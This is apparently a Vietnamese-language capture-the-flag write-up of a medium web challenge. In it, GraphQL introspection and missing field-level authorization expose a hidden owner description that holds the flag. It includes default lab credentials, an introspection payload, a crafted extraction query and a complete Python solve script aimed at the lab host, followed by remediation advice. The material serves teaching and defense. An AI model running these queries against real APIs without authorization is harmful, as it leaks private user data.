---
title: "secret_supernovas"
ctf_event: "CSS_CTF_2026"
category: "web"
difficulty: "Medium"
points: 210
date: "2026-09-30"
operator: "r00tK1ngX"
flag: "CSSCTF{we_l000ve_grafs}"
tags: [web, graphql, introspection, information_disclosure, sveltekit, field_traversal]
---

# 🚩 [WRITEUP] Secret Supernovas (WEB - 210 PTS)

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt cốt lõi**: Bài thi khai thác lỗ hổng bảo mật trên một ứng dụng thiên văn học hiện đại xây dựng trên kiến trúc **SvelteKit + GraphQL Backend**. Ứng dụng cung cấp cổng đăng nhập với thông tin người dùng mặc định (`cadet / star`). Giao diện người dùng (UI) chỉ hiển thị các thông số thiên văn của các vì sao (`spectralClass`, `magnitude`, `classification`). Tuy nhiên, backend GraphQL không tắt tính năng **Schema Introspection** và không áp dụng kiểm soát truy cập cấp độ trường (**Field-Level Authorization**). Bằng cách khai thác quan hệ đối tượng ẩn `Star.owner` $\to$ `Person`, ta truy vấn xuyên qua trường `description` của chủ sở hữu ngôi sao `Black Canary`, trích xuất cờ thành công.
- **Mục tiêu tác chiến**: Tìm kiếm thông tin bí mật ẩn giấu trong dữ liệu vũ trụ của Star City.
- **Lỗ hổng cốt lõi**: Bật GraphQL Introspection trong môi trường Production và thiếu phân quyền truy cập trường nhạy cảm (GraphQL Broken Object Level Authorization / Information Disclosure).
- **Chiến lợi phẩm**: `CSSCTF{we_l000ve_grafs}`

---

## 02. TRINH SÁT & MỔ XẺ GIAO DIỆN (RECON & GRAPHQL DISCOVERY)

### A. Triage Ban Đầu & Luồng Xác Thực
- Cổng dịch vụ: `http://34.116.80.78:9982/`
- Trang `/login` cung cấp sẵn tài khoản: `cadet / star`.
- Đăng nhập thành công thiết lập session cookie và điều hướng vào trang tra cứu danh mục vì sao.

### B. Phân Tích JavaScript Bundles & Endpoint GraphQL
- Bóc tách chunk JS phía client: `nodes/2.C521ycad.js`.
- Phát hiện client gửi truy vấn HTTP `POST` đến endpoint `/graphql`:
  ```graphql
  query GetStars {
    stars {
      id
      name
      spectralClass
      magnitude
      classification
      galaxy { name }
    }
  }
  ```
- Giao diện người dùng hoàn toàn không hiển thị trường người sở hữu.

---

## 03. TƯ DUY TÁC GIẢ & Ý ĐỒ THIẾT KẾ LAB (AUTHOR MINDSET)

- 🎯 **Tác giả muốn người chơi học được gì? (Author's Pedagogical Goal)**:
  1. **Hiểu bản chất GraphQL vs REST**: Trong kiến trúc REST, backend quyết định dữ liệu trả về (`Over-fetching/Under-fetching`). Nhưng trong GraphQL, client có quyền năng yêu cầu bất kỳ trường nào có trong Schema trừ khi bị phân quyền chặn lại.
  2. **Kỹ năng Schema Introspection**: Kiểm tra cấu trúc Schema bí mật của hệ thống thông qua `__schema` và `__type`.
  3. **Lỗ hổng "Client-side Blindness" (Giấu dữ liệu ở Frontend nhưng hở ở Backend)**: Rất nhiều lập trình viên nghĩ rằng chỉ cần không render dữ liệu lên HTML/React/Svelte thì dữ liệu đó là an toàn. Lab này dạy người chơi nguyên lý bảo mật: *"Never rely on frontend obfuscation for backend security"*.

- 🕳️ **Bẫy tâm lý (The Rabbit Hole)**:
  - Một số người chơi cố gắng tìm kiếm lỗ hổng SQL Injection trên các tham số tìm kiếm hoặc cố gắng bypass xác thực admin, trong khi bản chất bài toán là một bài GraphQL Information Leakage thuần túy.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)

### Bước 1: Khai Thác Schema Introspection
Gửi payload Introspection tiêu chuẩn đến `POST /graphql`:
```json
{
  "query": "{ __schema { types { name fields { name type { name kind ofType { name } } } } } }"
}
```
Phát hiện type `Star` liên kết với type `Person`:
```graphql
type Star {
  id: ID!
  name: String!
  classification: String
  owner: Person
}

type Person {
  id: ID!
  first_name: String
  last_name: String
  description: String
  date_of_birth: String
}
```

### Bước 2: Xây Dựng Truy Vấn Bóc Tách Trường Nhạy Cảm
Soạn truy vấn tùy biến yêu cầu trường `owner.description`:
```graphql
query ExfiltrateSecret {
  stars {
    id
    name
    classification
    owner {
      id
      first_name
      last_name
      description
    }
  }
}
```

### 💻 PoC / Exploit Script Hoàn Chỉnh (`solve.py`)
```python
import requests

TARGET_URL = "http://34.116.80.78:9982"

def solve():
    session = requests.Session()
    # 1. Đăng nhập với tài khoản cadet
    session.post(f"{TARGET_URL}/login", data={"username": "cadet", "password": "star"})

    # 2. Gửi GraphQL query khai thác quan hệ ẩn
    query = """
    query LeakedStars {
      stars {
        id
        name
        classification
        owner {
          id
          first_name
          last_name
          description
        }
      }
    }
    """
    res = session.post(f"{TARGET_URL}/graphql", json={"query": query}).json()
    stars = res.get("data", {}).get("stars", [])
    for star in stars:
        owner = star.get("owner") or {}
        desc = owner.get("description") or ""
        if "CSSCTF{" in desc:
            print(f"[+] Flag captured from {star.get('name')}: {desc}")
            return desc

if __name__ == "__main__":
    solve()
```

---

## 05. CHIẾN LỢI PHẨM (FLAG CAPTURE)
```text
CSSCTF{we_l000ve_grafs}
```

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Kỹ thuật thu nạp**: Kỹ thuật trinh sát Schema GraphQL tự động, phân tích mối quan hệ Object Graph (Node-to-Edge Traversal).
- 🛠️ **Công cụ đề xuất**: Burp Suite extension `InQL`, `GraphQL Voyager`, `Altair GraphQL Client`.
- ⚠️ **Bài học kinh nghiệm**: Luôn kiểm tra khả năng Introspection và khả năng truy vấn vòng lặp/truy vấn trường nhạy cảm trên mọi API GraphQL gặp phải trong pentest.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- 🛡️ **Vô hiệu hóa Schema Introspection trong Production**: Tắt cờ `introspection: false` trong GraphQL Server (Apollo, Yoga, GraphQL-Ruby).
- 🔒 **Áp dụng Field-Level Authorization (Directive `@auth`)**: Thiết lập middleware kiểm tra quyền hạn trước khi resolver của trường `owner` hoặc `description` thực thi.
- 📐 **Query Depth & Complexity Limiting**: Giới hạn độ sâu truy vấn và chặn client yêu cầu các đối tượng không phục vụ chức năng nghiệp vụ của người dùng thường.
